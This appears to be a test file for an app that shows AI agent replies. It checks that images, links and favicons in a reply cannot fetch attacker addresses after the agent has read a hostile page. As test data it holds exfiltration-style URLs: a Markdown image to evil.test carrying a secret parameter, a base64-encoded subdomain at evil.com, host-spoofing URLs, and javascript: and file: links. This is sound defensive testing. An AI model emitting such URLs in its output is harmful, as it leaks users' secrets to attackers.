import { expect, test } from "bun:test";
import { readFileSync } from "node:fs";
import { createElement } from "../apps/web/node_modules/react/index.js";
import { renderToStaticMarkup } from "../apps/web/node_modules/react-dom/server.node.js";
import ReactMarkdown from "../apps/web/node_modules/react-markdown/index.js";
import { PICTURES_AS_LINKS } from "../apps/web/src/components/ai/picture-link.tsx";
import { faviconHost, faviconSrc } from "../apps/web/src/lib/favicon-policy.ts";
import { isArrivingPicture, isOpenable, isStoredPicture } from "../apps/mobile/src/lib/reply-links.ts";

// A mate that read a hostile page can be made to write an address with what
// it knows in it. Nothing in a reply may fetch such an address by itself.

const home = "https://happy-otter-1.convex.cloud", file = "/api/storage/0b9f6a52-1c1e-4b57-9c0e-3f1d2a4b5c6d";

test("the phone draws pictures from our own storage only", () => {
  expect(isStoredPicture(home + file, home)).toBe(true);
  expect(isStoredPicture(`${home}${file}`, `${home}/`)).toBe(true);
  for (const url of [`https://evil.test${file}`, `https://happy-otter-1.convex.cloud.evil.test${file}`, `https://happy-otter-1.convex.cloud@evil.test${file}`, `https://evil.test\\@happy-otter-1.convex.cloud${file}`, `https://other-1.convex.cloud${file}`, `${home}/x?${file}`, `${home}${file}/x`, `http://happy-otter-1.convex.cloud${file}`, "data:image/png;base64,AA", ""]) expect([url, isStoredPicture(url, home)]).toEqual([url, false]);
  expect(isArrivingPicture(`${home}/api/stor`, home)).toBe(true);
  expect(isArrivingPicture(`${home}${file.slice(0, 30)}`, home)).toBe(true);
  expect(isArrivingPicture("https://evil.test/a", home)).toBe(false);
});

test("its links open web pages and mail, and no other app", () => {
  for (const url of ["https://example.com", "HTTP://example.com/a", "mailto:a@b.co"]) expect(isOpenable(url)).toBe(true);
  for (const url of ["tel:123", "sms:1&body=x", "shortcuts://run", "javascript:alert(1)", "file:///etc", "mates://x", "/a", "https:", " https://x.y"]) expect([url, isOpenable(url)]).toEqual([url, false]);
});

test("on the web, what an agent wrote shows a picture as a link", () => {
  const html = renderToStaticMarkup(createElement(ReactMarkdown, { components: PICTURES_AS_LINKS }, "![Chart](https://evil.test/a.png?k=secret) ![](/api/x)"));
  expect(html).not.toContain("<img");
  expect(html).toContain('<a href="https://evil.test/a.png?k=secret" target="_blank" rel="noreferrer">Chart</a>');
  // Every place that draws Markdown by itself says what becomes of a picture.
  for (const f of ["agent-thread/agent-thread", "apps/design-step", "apps/back/playbook/readme-section"]) for (const use of readFileSync(new URL(`../apps/web/src/components/${f}.tsx`, import.meta.url), "utf8").match(/<ReactMarkdown[^]*?>/g)) expect(use).toContain("PICTURES_AS_LINKS");
});

test("a site's icon is asked for by the site, never by a name put before it", () => {
  expect(faviconSrc("https://c2VjcmV0.evil.com/x")).toBe("/api/favicon?host=evil.com");
  expect(faviconHost("a.b.example.co.uk")).toBe("example.co.uk");
  expect(faviconHost("www.example.com")).toBe("example.com");
  expect(faviconHost("127.0.0.1")).toBe(null);
});
